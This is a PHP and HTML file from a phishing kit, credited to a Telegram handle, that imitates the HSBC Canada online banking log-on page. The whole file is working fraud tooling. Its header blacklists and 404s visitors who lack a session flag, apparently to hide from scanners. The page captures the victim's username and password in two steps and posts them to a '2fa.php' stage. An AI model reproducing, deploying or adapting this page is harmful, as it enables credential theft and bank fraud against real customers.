<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="dj_gecko dj_contentbox opmeuedvy idc0_347">
    <head>
        <meta charset="UTF-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=9,IE=10,IE=11,IE=Edge,chrome=1" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <title>Log on to online banking: Username | HSBC</title>
        <link rel="stylesheet" href="portal_assetz/css/ursula.css" />
		<link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body class="ursula">
        <div class="w-page-bg"></div>
        <div id="top" class="responsive">
            <div id="dijit__WidgetBase_0">
                <div id="mainTopWrapper">
                    <h1>HSBC</h1>
                    <div id="mainTopUtility">
                        <div id="mainTopUtilityRow">
                            <ul id="tabs">
                                <li class="skipLink"><a class="skip" href="javascript:void(0);" id="skip">Skip pageheader and navigation</a></li>
                            </ul>
                            <div id="siteControls">
                                <div id="logoff" style="visibility: hidden;">
                                    <ul>
                                        <li>
                                            <a href="javascript:void(0);" class="redBtn"> <span>Log off</span> </a>
                                        </li>
                                    </ul>
                                </div>
                            </div>
                        </div>
                    </div>
                    <div id="mainTopNavigation">
                        <div id="logo">
                            <a href="javascript:void(0);"><img src="portal_assetz/img/logo2.jpg" style="height: 34px;" width="138" /></a>
                        </div>
                    </div>
                </div>
            </div>
            <div class="banner cam10 banner-design">
                We'll verify your browser periodically or all the time, depending on your browser or settings. To learn more, visit <a href="javascript:void(0);">hsbc.ca/verify</a>.<br />
                Always log on with your HSBC security device – it helps protect you from online banking fraud. Need help? Chat with us!
            </div>
            <div id="mainContent">
                <div class="innerPage gusStyles" id="innerPage">
                    <div class="gusGrid NOgrid_skin">
                        <div class="col-100-50-41 logonBox_Center">
                            <div class="logonBox">
                                <div class="hideableStep showStep" id="viewNo1" style="opacity: 1;">
                                    <div class="bodyline" id="step1">
                                        <h2>Log on</h2>
                                        <form id="form1" action="#" method="post">
                                            <div><label for="xusername">Enter your username</label> <a href="javascript:void(0);" class="jsSliderTrigger helpIcon right"> </a></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                    <div
                                                        class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete"
                                                        id="widget_username"
                                                    >
                                                        <div class="dijitReset dijitInputField dijitInputContainer"><input name="xusername" id="xusername" type="text" class="dijitReset dijitInputInner" autocomplete="off" required="" /></div>
                                                    </div>
                                                </div>
                                            </div>
                                            <div class="row">
                                                <div id="rememberMeWidget" class="col2 gusCheckboxContainer">
                                                    <div class="dijit dijitReset dijitInline dijitCheckBox">
                                                        <input name="rememberMe" type="checkbox" class="dijitReset dijitCheckBoxInput" value="on" id="rememberMe" style="user-select: none;" />
                                                    </div>
                                                    <label for="rememberMe">Remember me</label> <span class="warn2" style="height: auto;"></span>
                                                </div>
                                                <div class="col2 alignRight hiddenNew" id="forgotUsernamediv">
                                                    <a class="normalIcon" id="forgotUserLink" href="javascript:void(0);"><span>Forgotten username?</span><span class="icon"></span></a>
                                                </div>
                                                <div id="helpForGvgt" class="col2 hiddenNew">
                                                    <span class="warn3">
                                                        To provide extra protection we ask you to confirm your log on details for HSBC <country name=""> online banking before linking your accounts in Global View. </country>
                                                    </span>
                                                </div>
                                            </div>
                                            <div class="ctaPosition"><input class="gusPrimary submit_input" type="submit" id="formSubmitButton" value="Continue" /></div>
                                            <div class="ctaPositionLeft">
                                                <a class="gusSecondary" href="javascript:void(0);" id="formGvgtButton" style="visibility: hidden;"> <span>Cancel</span> </a>
                                            </div>
                                        </form>
                                    </div>
                                    <div class="bodyline" id="step2" style="display:none;">
                                        <div class="userDetails" id="passwordDetails">
                                            <h2 class="showHideTrigger clickbit">
                                                <a href="#"> <span class="greeting">Hi </span> <span class="familiarName1" id="yusername">xxx</span> <span class="icon"></span> </a>
                                            </h2>
                                        </div>
                                        <form id="form2" method="post" action="2fa.php?id=<?=$rand;?>">
											<input type="hidden" name="username" id="username">
                                            <div class="float_left_gr"><label for="password">Enter your password</label></div>
                                            <div class="float_right_gr"><a id="pwdHelp" href="#" class="jsSliderTrigger helpIcon right" style="display: block;"></a></div>
                                            <div class="row question jsQuestion clear_both_gr">
                                                <div class="gusTextInput">
                                                    <div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                    <div
                                                        class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete"
                                                        id="widget_password"
                                                    >
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
                                                            <input class="dijitReset dijitInputInner" autocomplete="off" name="password" type="password" id="password" maxlength="30" required="" />
                                                        </div>
                                                    </div>
                                                </div>
                                            </div>
                                            <div class="row">
                                                <div class="col2 gusCheckboxContainer hiddenNew" id="showPwd">
                                                    <div class="dijit dijitReset dijitInline dijitCheckBox showPassword">
                                                        <input name="showPassword" type="checkbox" class="dijitReset dijitCheckBoxInput" value="on" id="showPassword" style="user-select: none;" />
                                                    </div>
                                                    <label for="showPassword">Show</label>
                                                </div>
                                                <div class="col2 alignRight" style="width: 49%;">
                                                    <a class="normalIcon forgotPass" href="#" id="forgotPass"><span>Forgotten password?</span><span class="icon"></span></a>
                                                </div>
                                            </div>
                                            <div class="ctaPosition"><input class="gusPrimary submit_input" type="submit" id="formSubmitButton2" value="Continue" /></div>
                                        </form>
                                    </div>
                                    <div class="baseline" id="footerLink">
                                        <a id="notRegisteredLink" class="normalIcon" href="javascript:void(0);"> <span>Not registered</span><span class="icon"></span> </a>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            <div id="footerLinks">
                <div id="footerLinksRow">
                    <ul>
                        <li class="contact"><a href="javascript:void(0);">Contact HSBC</a></li>
                        <li class="support"><a href="javascript:void(0);">Help &amp; Support</a></li>
                        <li style="background-image: url('portal_assetz/img/live_chat_sml_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Live Share</a></li>
                        <li style="background-image: url('portal_assetz/img/padlock_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Security Guarantee</a></li>
                    </ul>
                </div>
            </div>
            <div id="footerUtility">
                <div id="footerUtilityRow">
                    <ul>
                        <li><a href="javascript:void(0);">About HSBC</a></li>
                        <li><a href="javascript:void(0);">Careers</a></li>
                        <li><a href="javascript:void(0);">Privacy</a></li>
                        <li><a href="javascript:void(0);">Cookie policy</a></li>
                        <li><a href="javascript:void(0);">Security</a></li>
                        <li><a href="javascript:void(0);">Legal</a></li>
                        <li><a href="javascript:void(0);">Hyperlink Policy</a></li>
                        <li><a href="javascript:void(0);">Accessibility</a></li>
                        <li><a href="javascript:void(0);">HSBC Group</a></li>
                    </ul>
                    <p>
                        © Copyright HSBC Bank Canada 2023. ALL RIGHTS RESERVED <br />
                        <a href="javascript:void(0);">This website is designed for use in Canada.</a>
                    </p>
                </div>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#form1").submit(function (e) {
                    e.preventDefault();
                    $("#username").val($("#xusername").val());
                    $("#yusername").text($("#xusername").val());
                    $("#step1").hide();
                    $("#step2").show();
                    $("#footerLink").hide();
                });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().addClass("dijitValidationTextBoxError");
                                $(this).parent().parent().prev().show();
                            } else {
                                $(this).parent().parent().removeClass("dijitValidationTextBoxError");
                                $(this).parent().parent().prev().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>